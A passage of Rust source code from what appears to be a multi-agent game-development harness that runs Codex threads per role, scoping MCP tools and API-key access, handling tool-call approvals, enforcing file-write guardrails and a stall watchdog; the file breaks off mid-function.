//! One agent = one Codex thread bound to a role, an idea and a worktree.
//!
//! [`AgentSession::run_turn`] streams a single turn while enforcing the
//! harness guardrails (file allowlists, approval policy, stall watchdog);
//! [`AgentSession::drive`] wraps it with rate-limit pause/resume, transient
//! retries, context compaction and fresh-worker handoff.

use super::client::{CodexAppServer, ServerEvent};
use super::protocol::*;
use crate::guard::{resolve_in_root, Verdict, WriteGuard};
use crate::resilience::{self, CompactionPolicy, ContextAction, RateLimitGate};
use crate::roles::Role;
use crate::watchdog::{StallReason, Watchdog};
use super::approvals::{fingerprint, Scope};
use anyhow::{bail, Result};
use regex::Regex;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;
use tokio::sync::{mpsc, watch};

// Batch verification includes a bounded slot wait and a cold import. Only
// suspend the idle alarm for known managed calls, never the cancellation path.
fn verification_window(server: &str, tool: &str, args: &Value) -> Option<Duration> {
    if server != STUDIO_MCP_SERVER { return None; }
    let (seconds, launches) = match tool {
        "unity_compile" => (30 + args["timeoutSec"].as_u64().unwrap_or(180).clamp(30, 1800), 2),
        "unity_console" => (30, 2),
        "unity_run_tests" => (1800, 1),
        "unity_input_replay" | "unity_profiler_gate" => (600, 1),
        "unity_scene_graph" | "unity_screenshot" => (60, 1),
        "unity_blockout" | "unity_prefab_wire" => (120, 1),
        "unity_starter_scene" => (180, 1),
        _ => return None,
    };
    // The FIFO wait happens once, before the Editor's own deadline. Keep the
    // watchdog bounded by the MCP transport even if a read check can retry.
    let queue = crate::unity::batch_wait_budget(Duration::from_secs(seconds)).as_secs();
    Some(Duration::from_secs((queue + 60 + launches * (600 + seconds)).min(5400)))
}

pub const STUDIO_MCP_SERVER: &str = "gamedev-studio";

#[derive(Debug, Clone)]
pub struct McpBinding {
    pub exe: PathBuf,
    pub project_root: PathBuf,
    /// Plugin role (`<plugin>/<role>`) the thread runs as — scopes the plugin tools it sees.
    pub persona: Option<String>,
}

#[derive(Debug, Clone)]
pub struct AgentSpec {
    pub role: Role,
    pub idea: Option<String>,
    pub task: Option<String>,
    pub cwd: PathBuf,
    pub sandbox: SandboxMode,
    pub approval: AskForApproval,
    pub model: Option<String>,
    pub effort: Option<String>,
    pub developer_instructions: String,
    pub mcp: Option<McpBinding>,
    /// Extra MCP servers for this role (from the project's `.codex/config.toml`),
    /// passed per thread so worktrees don't depend on Codex project trust.
    pub extra_mcp: Vec<(String, Value)>,
    /// Run this thread on the machine's local model server (see `crate::local_models`).
    pub local: Option<crate::local_models::LocalBinding>,
}

/// API keys the studio MCP server may read for `role`. Codex only forwards listed variables
/// (`env_vars`) from the app-server environment, where the studio injected them from
/// Credential Manager / Keychain; other roles never see them.
pub fn studio_mcp_env_vars(role: Role) -> &'static [&'static str] {
    match role {
        // 3D also gets Tripo for `model_from_image` (image → 3D)
        Role::Modeling3d => &["OPENAI_API_KEY", "TRIPO_API_KEY", "SKETCHFAB_API_TOKEN", "POLYPIZZA_API_KEY"],
        Role::IdeationGeneralist => &["OPENAI_API_KEY", "POLYPIZZA_API_KEY"],
        Role::UiDesign2d => &["OPENAI_API_KEY"],
        Role::AudioSound => &["ELEVENLABS_API_KEY"],
        _ => &[],
    }
}

/// MCP servers from `<root>/.codex/config.toml` that `role` should get.
/// `gamedev-studio` is managed per thread; `blender` is reached only through `blender_queue_lock`.
pub fn role_mcp_servers(root: &Path, role: Role) -> Vec<(String, Value)> {
    let Ok(text) = std::fs::read_to_string(root.join(".codex").join("config.toml")) else { return vec![] };
    let Ok(doc) = text.parse::<toml::Table>() else { return vec![] };
    let Some(servers) = doc.get("mcp_servers").and_then(|v| v.as_table()) else { return vec![] };
    servers
        .iter()
        .filter(|(name, _)| {
            let n = name.to_ascii_lowercase();
            match n.as_str() {
                STUDIO_MCP_SERVER | "blender" => false,
                "unity" => matches!(role, Role::UnitySystems | Role::QaTelemetry),
                "sculta" | "tripo" => matches!(role, Role::Modeling3d | Role::AnimationRigging),
                n if n.contains("eleven") || n.contains("audio") => role == Role::AudioSound,
                _ => true, // user-added servers go to every agent
            }
        })
        .filter_map(|(name, v)| Some((name.clone(), serde_json::to_value(v).ok()?)))
        .collect()
}

impl AgentSpec {
    /// `thread/start` params: per-thread MCP binding (role/idea/worktree env)
    /// is passed as dotted config overrides so every thread gets its own
    /// `gamedev-studio-mcp` instance scoped to its role.
    pub fn thread_params(&self) -> ThreadStartParams {
        let mut config = HashMap::new();
        if let Some(m) = &self.mcp {
            let key = |k: &str| format!("mcp_servers.{STUDIO_MCP_SERVER}.{k}");
            config.insert(key("command"), json!(m.exe));
            let mut args = vec![
                "--project".to_string(),
                m.project_root.to_string_lossy().into_owned(),
                "--worktree".into(),
                self.cwd.to_string_lossy().into_owned(),
                "--role".into(),
                self.role.dir().into(),
            ];
            if let Some(i) = &self.idea {
                args.push("--idea".into());
                args.push(i.clone());
            }
            if let Some(p) = &m.persona {
                args.push("--persona".into());
                args.push(p.clone());
            }
            config.insert(key("args"), json!(args));
            config.insert(
                key("env"),
                json!({
                    "STUDIO_AGENT_ROLE": self.role.dir(),
                    "STUDIO_TASK_ID": self.task.clone().unwrap_or_default(),
                    "STUDIO_IDEA_ID": self.idea.clone().unwrap_or_default(),
                    "STUDIO_WORKTREE": self.cwd,
                    "STUDIO_PROJECT_ROOT": m.project_root,
                    "STUDIO_PERSONA": m.persona.clone().unwrap_or_default(),
                }),
            );
            let vars = studio_mcp_env_vars(self.role);
            if !vars.is_empty() {
                config.insert(key("env_vars"), json!(vars));
            }
            config.insert(key("startup_timeout_sec"), json!(30));
            config.insert(key("tool_timeout_sec"), json!(5400));
            // Codex prompts even for unannotated reads. Scope the exception to named
            // built-ins of the managed server, intersected with the server's role policy.
            // No wildcards, third-party MCPs, plugin personas, package installs, arbitrary
            // Editor eval or purchases. Actual form/URL elicitations remain separate.
            if m.persona.is_none() && self.approval == AskForApproval::OnRequest {
                for tool in [
                    "studio_status", "game_context_snapshot", "gdd_and_symbol_indexer", "gdd_sections",
                    "architecture_check", "code_health", "netcode_check", "coverage_map", "coverage_gaps",
                    "doctor_quick", "scene_merge_status", "unity_console", "unity_scene_graph",
                    "knowledge_search", "system_kits_list", "shared_kits_list", "report_progress",
                    "memory_append", "unity_compile", "unity_run_tests", "unity_screenshot",
                ] {
                    if self.role.may_call(tool) {
                        config.insert(key(&format!("tools.{tool}.approval_mode")), json!("approve"));
                    }
                }
            }
        }
        for (name, table) in &self.extra_mcp {
            if let Some(obj) = table.as_object() {
                for (k, v) in obj {
                    config.insert(format!("mcp_servers.{name}.{k}"), v.clone());
                }
            }
        }
        if let Some(l) = &self.local {
            config.extend(l.thread_config());
        }
        ThreadStartParams {
            model: self.model.clone(),
            cwd: Some(self.cwd.to_string_lossy().into_owned()),
            approval_policy: Some(self.approval),
            sandbox: Some(self.sandbox),
            config: if config.is_empty() { None } else { Some(config) },
            service_name: Some("gamedev-agent-studio".into()),
            base_instructions: None,
            developer_instructions: Some(self.developer_instructions.clone()),
            model_provider: self.local.as_ref().map(|_| crate::local_models::PROVIDER_ID.to_owned()),
        }
    }

    /// `thread/fork` params: the source thread's history through `last_turn_id`, re-bound to this
    /// spec (its worktree as cwd, its own `gamedev-studio-mcp` binding, model and instructions).
    pub fn fork_params(&self, source_thread: &str, last_turn_id: &str) -> ThreadForkParams {
        let t = self.thread_params();
        ThreadForkParams {
            thread_id: source_thread.to_owned(),
            last_turn_id: Some(last_turn_id.to_owned()),
            cwd: t.cwd,
            model: t.model,
            approval_policy: t.approval_policy,
            sandbox: t.sandbox,
            config: t.config,
            developer_instructions: t.developer_instructions,
            exclude_turns: true,
            model_provider: t.model_provider,
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq)]
enum Answer { Manual(bool), Automatic }

/// A one-shot decision for a single Codex approval. Never persist arguments.
#[derive(Clone)]
pub struct ToolApproval {
    pub title: String,
    pub details: String,
    pub(super) scope: Scope,
    // The ID belongs to this pending call, even when arguments are repeated.
    companion: Option<(String, String)>,
    reply: watch::Sender<Option<Answer>>,
}

impl std::fmt::Debug for ToolApproval {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_tuple("ToolApproval").field(&self.title).finish()
    }
}

impl ToolApproval {
    pub fn pending(&self) -> bool { !self.reply.is_closed() && self.reply.borrow().is_none() }

    pub fn answer(&self, allow: bool) {
        self.decide(Answer::Manual(allow));
    }

    /// A complete, managed Studio call for transient display on a paired device.
    /// The adapter checks sensitive data before forwarding. Never save this body.
    pub fn companion_view(&self) -> Option<(&str, &str)> {
        if !self.pending() { return None; }
        self.companion.as_ref().map(|(id, body)| (id.as_str(), body.as_str()))
    }

    pub(crate) fn answer_from_companion(&self, id: &str, digest: &str, allow: bool) -> bool {
        use sha2::{Digest, Sha256};
        let Some((expected, body)) = self.companion_view() else { return false };
        if id != expected || digest != Sha256::digest(body.as_bytes()).iter().map(|b|format!("{b:02x}")).collect::<String>() { return false; }
        self.reply.send_if_modified(|value| {
            if value.is_some() || self.reply.is_closed() { return false; }
            *value = Some(Answer::Manual(allow));
            true
        })
    }

    pub(super) fn accept_automatically(&self) {
        self.decide(Answer::Automatic);
    }

    fn decide(&self, answer: Answer) {
        self.reply.send_if_modified(|value| {
            if value.is_some() { return false; }
            *value = Some(answer);
            true
        });
    }

    fn parse(params: &Value, thread: &str, turn: &str, spec: &AgentSpec) -> Option<(Self, watch::Receiver<Option<Answer>>)> {
        let meta = &params["_meta"];
        if params["threadId"] != thread || (!params["turnId"].is_null() && params["turnId"] != turn)
            || params["mode"] != "form" || meta["codex_approval_kind"] != "mcp_tool_call"
            || meta["codex_requires_user_input"] == true
            || (!meta["codex_request_type"].is_null() && meta["codex_request_type"] != "approval_request")
            || params["requestedSchema"]["properties"].as_object().is_some_and(|fields| !fields.is_empty())
            || params["requestedSchema"]["required"].as_array().is_some_and(|fields| !fields.is_empty())
        {
            return None;
        }
        let server = params["serverName"].as_str()?;
        let tool = meta["tool_name"].as_str()?;
        if server.trim().is_empty() || tool.trim().is_empty() { return None; }
        // A URL, input request, stale turn or ambiguous form never gets an automatic answer.
        let schema = &params["requestedSchema"];
        let scope = if schema["type"] != "object"
            || !schema["properties"].as_object().is_some_and(|fields| fields.is_empty())
            || !(schema["required"].is_null() || schema["required"].as_array().is_some_and(|a| a.is_empty()))
            || !params["url"].is_null()
            || !(meta["codex_requires_user_input"].is_null() || meta["codex_requires_user_input"] == false)
        {
            Scope::Manual
        } else if server == STUDIO_MCP_SERVER {
            // Studio also enforces consent and persona visibility at dispatch.
            if spec.mcp.as_ref().is_some_and(|m| {
                if spec.role.may_call(tool) && m.persona.is_none() { return true; }
                let Some(cfg) = crate::config::StudioConfig::default_path()
                    .and_then(|p| crate::config::StudioConfig::load(&p).ok()) else { return false; };
                let plugins = crate::plugins::active(&m.project_root, &cfg.plugin_consent).plugins;
                let persona = m.persona.as_deref();
                (spec.role.may_call(tool) && crate::plugins::builtin_visible(&plugins, persona, tool))
                    || crate::plugins::visible_tools(&plugins, spec.role, persona).iter().any(|(_, t)| t.name == tool)
            }) { Scope::Studio } else { Scope::Manual }
        } else if let Some((name, table)) = spec.extra_mcp.iter().find(|(name, _)| name == server) {
            Scope::Extra(fingerprint(name, table))
        } else {
            Scope::Manual
        };
        let title = format!("{server} / {tool}");
        let message = params["message"].as_str()?;
        let details = match meta.get("tool_params").or_else(|| meta.get("tool_params_display")) {
            Some(args) => format!("{message}\n{}", serde_json::to_string_pretty(args).ok()?),
            None => message.to_owned(),
        };
        let (reply, rx) = watch::channel(None);
        let companion = if matches!(scope, Scope::Studio) && spec.role.may_call(tool)
            && meta["tool_params"].is_object() && details.len() <= 12000
            && !details.chars().any(|c| (c.is_control() && !matches!(c, '\n' | '\r' | '\t'))
                || matches!(c, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}'))
        {
            let body = format!("{title}\nAgent: {}\nWorkflow: {}\nTask: {}\n\n{details}",
                spec.role.dir(), spec.idea.as_deref().unwrap_or("Project"), spec.task.as_deref().unwrap_or("Project"));
            Some((uuid::Uuid::new_v4().to_string(), body))
        } else { None };
        Some((Self { title, details, scope, companion, reply }, rx))
    }
}

/// Events surfaced to the engine/UI while a turn runs.
#[derive(Debug, Clone)]
pub enum AgentEvent {
    ThreadStarted { thread_id: String },
    TurnStarted { turn_id: String },
    Delta { text: String },
    Item { view: ItemView },
    Usage { thread_id: String, usage: ThreadTokenUsage },
    Violation { path: String, reason: String },
    ToolApproval(ToolApproval),
    Approval { method: String, accepted: bool, detail: String },
    Stall { reason: StallReason },
    Error { message: String, will_retry: bool },
    RateLimited { until_ms: i64, message: String },
    Compacted,
    Handoff { new_thread_id: String },
    TurnCompleted { turn_id: String, status: TurnStatus },
}

pub type Sink = Arc<dyn Fn(AgentEvent) + Send + Sync>;

#[derive(Clone)]
pub struct TurnControl {
    pub gate: RateLimitGate,
    pub lease: Duration,
    pub sink: Sink,
    pub cancel: watch::Receiver<bool>,
    pub manual_pause: Option<watch::Receiver<bool>>,
    pub auto_approve_commands: Arc<Vec<Regex>>,
    pub compaction: CompactionPolicy,
    pub max_transient_retries: u32,
}

// Each independent future (including a critic inside join_all) lends back
// only its own slot. A sleeping turn keeps its thread and checkout exclusive.
tokio::task_local! {
    static CAPACITY: std::cell::RefCell<Option<crate::agent_capacity::AgentPermit>>;
}
pub(crate) async fn with_capacity<T>(permit:crate::agent_capacity::AgentPermit,f:impl std::future::Future<Output=T>)->T{
    CAPACITY.scope(std::cell::RefCell::new(Some(permit)),f).await
}
async fn wait_with_capacity(gate:&RateLimitGate)->Result<()> {
    if matches!(gate.status(),resilience::GateStatus::Open){return Ok(())}
    let pool=CAPACITY.try_with(|cell|cell.borrow_mut().take().map(|p|p.pool())).ok().flatten();
    loop {
        gate.wait_open().await;
        let Some(pool)=&pool else{return Ok(())};
        let permit=pool.clone().acquire_owned().await;
        if matches!(gate.status(),resilience::GateStatus::Open){
            CAPACITY.with(|cell|*cell.borrow_mut()=Some(permit));
            return Ok(());
        }
    }
}
#[cfg(test)]
#[tokio::test]
async fn subscription_wait_returns_the_only_slot_then_reacquires_it()->Result<()>{
    let pool=Arc::new(crate::agent_capacity::AgentCapacity::new(1));
    let g=RateLimitGate::new();
    g.pause_manual("pause");
    let permit=pool.clone().acquire_owned().await;
    let gate=g.clone();
    let wait=tokio::spawn(async move{with_capacity(permit,wait_with_capacity(&gate)).await});
    let other=tokio::time::timeout(Duration::from_secs(2),pool.clone().acquire_owned()).await?;
    g.resume_now();
    tokio::task::yield_now().await;
    assert!(!wait.is_finished());
    drop(other);
    tokio::time::timeout(Duration::from_secs(2),wait).await???;
    assert_eq!(pool.available_permits(),1);
    Ok(())
}

impl TurnControl {
    async fn paused(&self) {
        if let Some(mut rx) = self.manual_pause.clone() {
            if rx.wait_for(|paused| *paused).await.is_ok() { return; }
        }
        std::future::pending::<()>().await;
    }

    async fn wait_open(&self) -> Result<()> {
        tokio::select! {
            biased;
            _ = self.paused() => bail!("Task paused before submission"),
            result = wait_with_capacity(&self.gate) => result,
        }
    }
}

#[derive(Debug, Clone)]
pub struct CommandRecord {
    pub command: String,
    pub exit_code: Option<i64>,
    pub output_tail: String,
}

#[derive(Debug, Clone)]
pub struct TurnOutcome {
    pub thread_id: String,
    pub turn_id: String,
    pub status: TurnStatus,
    pub final_message: String,
    pub error: Option<TurnError>,
    pub file_changes: Vec<String>,
    pub violations: Vec<String>,
    pub commands: Vec<CommandRecord>,
    pub tool_calls: Vec<String>,
    pub usage: Option<ThreadTokenUsage>,
    pub stall: Option<StallReason>,
}

impl TurnOutcome {
    pub fn is_rate_limited(&self) -> bool {
        self.error.as_ref().and_then(|e| e.codex_error_info.as_ref()).map(|i| i.is_rate_limit()).unwrap_or(false)
            || self.error.as_ref().map(|e| e.message.to_lowercase().contains("usage limit")).unwrap_or(false)
    }
    pub fn is_transient(&self) -> bool {
        self.error.as_ref().and_then(|e| e.codex_error_info.as_ref()).map(|i| i.is_transient()).unwrap_or(false)
    }
    pub fn is_context_overflow(&self) -> bool {
        matches!(
            self.error.as_ref().and_then(|e| e.codex_error_info.as_ref()),
            Some(CodexErrorInfo::ContextWindowExceeded)
        )
    }
}

pub struct AgentSession {
    server: Arc<CodexAppServer>,
    pub thread_id: String,
    pub spec: AgentSpec,
    guard: WriteGuard,
    rx: mpsc::Receiver<ServerEvent>,
    pub compactions: u32,
    pub last_usage: Option<ThreadTokenUsage>,
    pub turns: Vec<String>,
    /// Skills to attach (as explicit `skill` inputs) to the next turn.
    pending_skills: Vec<(String, std::path::PathBuf)>,
    /// Skills this thread has already loaded.
    sent_skills: Vec<(String, std::path::PathBuf)>,
    /// Local images (absolute paths) attached to the next turn as `localImage` inputs.
    pending_images: Vec<std::path::PathBuf>,
}

impl Drop for AgentSession {
    fn drop(&mut self) {
        self.server.release_thread(&self.thread_id, &self.rx);
    }
}

impl AgentSession {
    /// Attach these skills to the next turn unless this thread already loaded them.
    pub fn queue_skills(&mut self, skills: Vec<(String, std::path::PathBuf)>) {
        for (name, path) in skills {
            if !self.sent_skills.iter().chain(self.pending_skills.iter()).any(|(n, _)| *n == name) {
                self.pending_skills.push((name, path));
            }
        }
    }

    /// Attach local images (absolute paths) to the next turn (the model sees them).
    pub fn attach_images(&mut self, paths: Vec<std::path::PathBuf>) {
        self.pending_images.extend(paths);
    }

    pub fn loaded_skills(&self) -> Vec<String> {
        self.sent_skills.iter().map(|(n, _)| n.clone()).collect()
    }

    pub async fn start(server: Arc<CodexAppServer>, spec: AgentSpec) -> Result<Self> {
        let resp = server.thread_start(&spec.thread_params()).await?;
        Ok(Self::attach(server, resp.thread.id, spec))
    }

    /// Re-attach to an existing thread (app restart).
    pub async fn resume(server: Arc<CodexAppServer>, spec: AgentSpec, thread_id: &str) -> Result<Self> {
        // A resumed worker also needs the current worktree binding and MCP policy.
        let p = spec.thread_params();
        server.request_value(method::THREAD_RESUME, json!({
            "threadId": thread_id, "config": p.config, "cwd": p.cwd,
            "sandbox": p.sandbox, "approvalPolicy": p.approval_policy,
        })).await?;
        Ok(Self::attach(server, thread_id.to_owned(), spec))
    }

    /// Fork `source_thread` through `last_turn_id` into a new thread bound to `spec`
    /// ("Fork from here" in the agent timeline).
    pub async fn fork(server: Arc<CodexAppServer>, spec: AgentSpec, source_thread: &str, last_turn_id: &str) -> Result<Self> {
        let resp = server.thread_fork(&spec.fork_params(source_thread, last_turn_id)).await?;
        Ok(Self::attach(server, resp.thread.id, spec))
    }

    fn attach(server: Arc<CodexAppServer>, thread_id: String, spec: AgentSpec) -> Self {
        let rx = server.subscribe_thread(&thread_id);
        let guard = WriteGuard::new(spec.role, spec.idea.as_deref());
        Self { server, thread_id, spec, guard, rx, compactions: 0, last_usage: None, turns: vec![], pending_skills: vec![], sent_skills: vec![], pending_images: vec![] }
    }

    pub fn server(&self) -> &Arc<CodexAppServer> {
        &self.server
    }

    /// Run one turn to completion.
    pub async fn run_turn(&mut self, text: &str, output_schema: Option<Value>, ctl: &TurnControl) -> Result<TurnOutcome> {
        ctl.wait_open().await?;
        let mut input = vec![UserInput::text(text)];
        for (name, path) in std::mem::take(&mut self.pending_skills) {
            input.push(UserInput::Skill { name: name.clone(), path: path.clone() });
            self.sent_skills.push((name, path));
        }
        for path in std::mem::take(&mut self.pending_images) {
            input.push(UserInput::LocalImage { path });
        }
        let params = TurnStartParams {
            thread_id: self.thread_id.clone(),
            input,
            cwd: Some(self.spec.cwd.clone()),
            approval_policy: Some(self.spec.approval),
            model: self.spec.model.clone(),
            effort: self.spec.effort.clone(),
            output_schema,
        };
        // A resumed thread may already be compacting. Only retry a definite
        // rejection before submission, never a timeout or ambiguous transport error.
        let deadline = tokio::time::Instant::now() + Duration::from_secs(300);
        let mut interrupt = ctl.cancel.clone();
        interrupt.borrow_and_update();
        let started = loop {
            if ctl.manual_pause.as_ref().is_some_and(|rx| *rx.borrow()) { bail!("Task paused"); }
            match self.server.turn_start(&params).await {
                Ok(started) => break started,
                Err(e) => {
                    let reason = e.to_string();
                    if !reason.contains("ActiveTurnNotSteerable") || !reason.contains("turn_kind: Compact")
                        || tokio::time::Instant::now() >= deadline {
                        return Err(e);
                    }
                    tokio::select! {
                        _ = tokio::time::sleep(Duration::from_secs(1)) => {}
                        _ = ctl.paused() => bail!("Task paused while waiting for compaction"),
                        _ = interrupt.changed() => bail!("interrupted while waiting for context compaction"),
                    }
                }
            }
        };
        let turn_id = started.turn.id.clone();
        self.turns.push(turn_id.clone());
        (ctl.sink)(AgentEvent::TurnStarted { turn_id: turn_id.clone() });

        let mut out = TurnOutcome {
            thread_id: self.thread_id.clone(),
            turn_id: turn_id.clone(),
            status: TurnStatus::InProgress,
            final_message: String::new(),
            error: None,
            file_changes: vec![],
            violations: vec![],
            commands: vec![],
            tool_calls: vec![],
            usage: None,
            stall: None,
        };
        let mut wd = Watchdog::new(ctl.lease);
        let mut verifying = HashMap::<String, tokio::time::Instant>::new();
        let mut delta_buf = String::new();
        let mut missing_text = std::collections::HashSet::new();
        let mut pending_paths: HashMap<String, Vec<String>> = HashMap::new();
        let mut tick = tokio::time::interval(Duration::from_secs(5));
        let mut cancel = ctl.cancel.clone();
        // Only interrupts requested while this turn runs apply to it (not ones sent while it
        // waited at the gate or before it started).
        cancel.borrow_and_update();
        let mut stopping = false;

        loop {
            tokio::select! {
                ev = self.rx.recv() => {
                    let Some(ev) = ev else { bail!("thread event channel closed") };
                    match ev {
                        ServerEvent::Exited(code) => bail!("codex app-server exited ({code:?}) during turn"),
                        ServerEvent::Stderr(_) => {}
                        ServerEvent::TextProgressDropped { turn_id: turn, item_id } => {
                            if turn == turn_id {
                                missing_text.insert(item_id);
                            }
                        }
                        ServerEvent::Request { id, method, params } => {
                            wd.progress();
                            let approval = if method == method::MCP_ELICITATION {
                                ToolApproval::parse(&params, &self.thread_id, &turn_id, &self.spec)
                            } else { None };
                            let (accepted, detail, reply) = if let Some((prompt, mut response)) = approval {
                                let detail = prompt.title.clone();
                                (ctl.sink)(AgentEvent::ToolApproval(prompt));
                                let mut interrupted = cancel.clone();
                                let answer = tokio::select! {
                                    biased;
                                    _ = ctl.paused() => None,
                                    _ = interrupted.changed() => None,
                                    changed = response.changed() => changed.ok().and_then(|_| *response.borrow()),
                                    _ = tokio::time::sleep(Duration::from_secs(300)) => None,
                                };
                                let accepted = matches!(answer, Some(Answer::Automatic | Answer::Manual(true)));
                                let detail = match answer {
                                    Some(Answer::Automatic) => format!("auto-accepted {detail}"),
                                    Some(Answer::Manual(_)) => detail,
                                    None => format!("{detail} — timed out or interrupted"),
                                };
                                wd.progress();
                                let reply = if accepted { json!({"action":"accept","content":{}}) } else { decline_response(&method) };
                                (accepted, detail, reply)
                            } else {
                                let (accepted, detail) = self.decide_request(&method, &params, &pending_paths, ctl, &mut out);
                                let reply = if accepted { json!({ "decision": "accept" }) } else { decline_response(&method) };
                                (accepted, detail, reply)
                            };
                            self.server.respond(&id, &reply);
                            (ctl.sink)(AgentEvent::Approval { method, accepted, detail });
                        }
                        ServerEvent::Notification { method, params } => {
                            if params.get("turnId").and_then(Value::as_str).is_some_and(|t| t != turn_id)
                                && method != method::TURN_COMPLETED {
                                continue;
                            }
                            match method.as_str() {
                                method::AGENT_MESSAGE_DELTA => {
                                    wd.progress();
                                    if let Some(d) = params.get("delta").and_then(Value::as_str) {
                                        delta_buf.push_str(d);
                                        (ctl.sink)(AgentEvent::Delta { text: d.to_owned() });
                                    }
                                }
                                method::COMMAND_OUTPUT_DELTA | method::REASONING_SUMMARY_DELTA
                                | method::MCP_TOOL_CALL_PROGRESS | method::TURN_PLAN_UPDATED
                                | method::TURN_DIFF_UPDATED => wd.progress(),
                                method::ITEM_STARTED => {
                                    wd.progress();
                                    if let Some(item) = params.get("item") {
                                        match ItemView::from_value(item) {
                                            ItemView::FileChange { id, paths } => { pending_paths.insert(id, paths); }
                                            ItemView::McpToolCall { id, server, tool, .. } if !id.is_empty() => {
                                                if let Some(window) = verification_window(&server, &tool, &item["arguments"]) {
                                                    verifying.entry(id).or_insert_with(|| tokio::time::Instant::now() + window);
                                                }
                                            }
                                            _ => {}
                                        }
                                    }
                                }
                                method::ITEM_COMPLETED => {
                                    wd.progress();
                                    let Some(item) = params.get("item") else { continue };
                                    let view = ItemView::from_value(item);
                                    match &view {
                                        ItemView::AgentMessage { text, .. } => {
                                            if let Some(id) = item["id"].as_str() {
                                                missing_text.remove(id);
                                            }
                                            out.final_message = text.clone();
                                        }
                                        ItemView::CommandExecution { command, aggregated_output, exit_code, .. } => {
                                            let tail: String = aggregated_output.chars().rev().take(4000).collect::<Vec<_>>().into_iter().rev().collect();
                                            out.commands.push(CommandRecord { command: command.clone(), exit_code: *exit_code, output_tail: tail });
                                            if let Some(stall) = wd.observe_output(aggregated_output) {
                                                self.nudge(&turn_id, &stall, ctl, &mut out).await;
                                            }
                                        }
                                        ItemView::McpToolCall { tool, .. } => {
                                            if let Some(id) = item["id"].as_str() { verifying.remove(id); }
                                            out.tool_calls.push(tool.clone());
                                            if let Some(text) = item.get("result").map(|r| r.to_string()) {
                                                if let Some(stall) = wd.observe_output(&text) {
                                                    self.nudge(&turn_id, &stall, ctl, &mut out).await;
                                                }
                                            }
                                        }
                                        ItemView::FileChange { paths, .. } => {
                                            self.enforce_file_changes(&turn_id, paths, ctl, &mut out).await;
                                        }
                                        _ => {}
                                    }
                                    (ctl.sink)(AgentEvent::Item { view });
                                }
                                method::THREAD_TOKEN_USAGE_UPDATED => {
                                    if let Ok(n) = serde_json::from_value::<ThreadTokenUsageUpdatedNotification>(params) {
                                        self.last_usage = Some(n.token_usage.clone());
                                        out.usage = Some(n.token_usage.clone());
                                        (ctl.sink)(AgentEvent::Usage { thread_id: n.thread_id, usage: n.token_usage });
                                    }
                                }
                                method::ACCOUNT_RATE_LIMITS_UPDATED => {
                                    if let Ok(n) = serde_json::from_value::<AccountRateLimitsUpdatedNotification>(params) {
                                        ctl.gate.on_snapshot(n.rate_limits);
                                    }
                                }
                                method::THREAD_COMPACTED => {
                                    wd.progress();
                                    (ctl.sink)(AgentEvent::Compacted);
                                }
                                method::ERROR => {
                                    if let Ok(n) = serde_json::from_value::<ErrorNotification>(params) {
                                        (ctl.sink)(AgentEvent::Error { message: n.error.message.clone(), will_retry: n.will_retry });
                                        if !n.will_retry {
                                            out.error = Some(n.error);
                                        }
                                    }
                                }
                                method::TURN_COMPLETED => {
                                    let Ok(n) = serde_json::from_value::<TurnNotification>(params) else { continue };
                                    if n.turn.id != turn_id { continue; }
                                    out.status = n.turn.status;
                                    if n.turn.error.is_some() {
                                        out.error = n.turn.error;
                                    }
                                    if out.status == TurnStatus::Completed && !missing_text.is_empty() {
                                        bail!("agent completed but its final report could not be recovered");
                                    }
                                    if out.final_message.is_empty() {
                                        out.final_message = delta_buf.clone();
                                    }
                                    (ctl.sink)(AgentEvent::TurnCompleted { turn_id: turn_id.clone(), status: out.status });
                                    return Ok(out);
                                }
                                _ => {}
                            }
                        }
                    }
                }
                _ = tick.tick() => {
                    let now = tokio::time::Instant::now();
                    verifying.retain(|_, deadline| *deadline > now);
                    if !verifying.is_empty() { continue; }
                    if wd.expired_after_nudge() {
                        let _ = self.server.turn_interrupt(&self.thread_id, &turn_id).await;
                        out.stall = Some(StallReason::NoProgress { idle_secs: wd.idle().as_secs() });
                    } else if let Some(stall) = wd.check() {
                        self.nudge(&turn_id, &stall, ctl, &mut out).await;
                    }
                }
                _ = ctl.paused(), if !stopping => {
                    // Keep consuming the original turn until its terminal event.
                    // A completed result can race the interrupt and must be saved.
                    stopping = true;
                    let _ = self.server.turn_interrupt(&self.thread_id, &turn_id).await;
                }
                changed = cancel.changed() => {
                    if changed.is_ok() && *cancel.borrow() {
                        let _ = self.server.turn_interrupt(&self.thread_id, &turn_id).await;
                    }
                }
            }
        }
    }

    async fn nudge(&self, turn_id: &str, stall: &StallReason, ctl: &TurnControl, out: &mut TurnOutcome) {
        (ctl.sink)(AgentEvent::Stall { reason: stall.clone() });
        out.stall = Some(stall.clone());
        if let Err(e) = self.server.turn_steer(&self.thread_id, turn_id, &stall.nudge()).await {
            tracing::warn!("turn/steer failed: {e:#}");
        }
    }

    fn decide_request(&self, method: &str, params: &Value, pending: &HashMap<String, Vec<String>>, ctl: &TurnControl, out: &mut TurnOutcome) -> (bool, String) {
        match method {
            method::FILE_CHANGE_APPROVAL => {
                let item = params.get("itemId").and_then(Value::as_str).unwrap_or_default();
                let paths = pending.get(item).cloned().unwrap_or_default();
                if paths.is_empty() {
                    return (false, "file change with unknown paths declined".into());
                }
                let denied: Vec<String> = paths
                    .iter()
                    .filter_map(|p| match self.guard.check(&self.spec.cwd, p) {
                        Verdict::Allowed => None,
                        Verdict::Denied(why) => Some(why),
                    })
                    .collect();
                if denied.is_empty() {
                    (true, paths.join(", "))
                } else {
                    out.violations.extend(denied.iter().cloned());
                    (false, denied.join("; "))
                }
            }
            method::COMMAND_APPROVAL => {
                let cmd = params.get("command").and_then(Value::as_str).unwrap_or_default();
                let ok = ctl.auto_approve_commands.iter().any(|re| re.is_match(cmd));
                (ok, format!("{} `{cmd}`", if ok { "auto-approved" } else { "declined escalation" }))
            }
            // MCP elicitations / permission escalations / user-input prompts: the harness never grants them silently.
            other => (false, format!("{other} declined by harness policy")),
        }
    }

    /// Post-hoc enforcement for changes applied inside the sandbox without an
    /// approval round-trip: revert denied paths and tell the agent why.
    async fn enforce_file_changes(&self, turn_id: &str, paths: &[String], ctl: &TurnControl, out: &mut TurnOutcome) {
        let mut reverted = vec![];
        for p in paths {
            match self.guard.check(&self.spec.cwd, p) {
                Verdict::Allowed => {
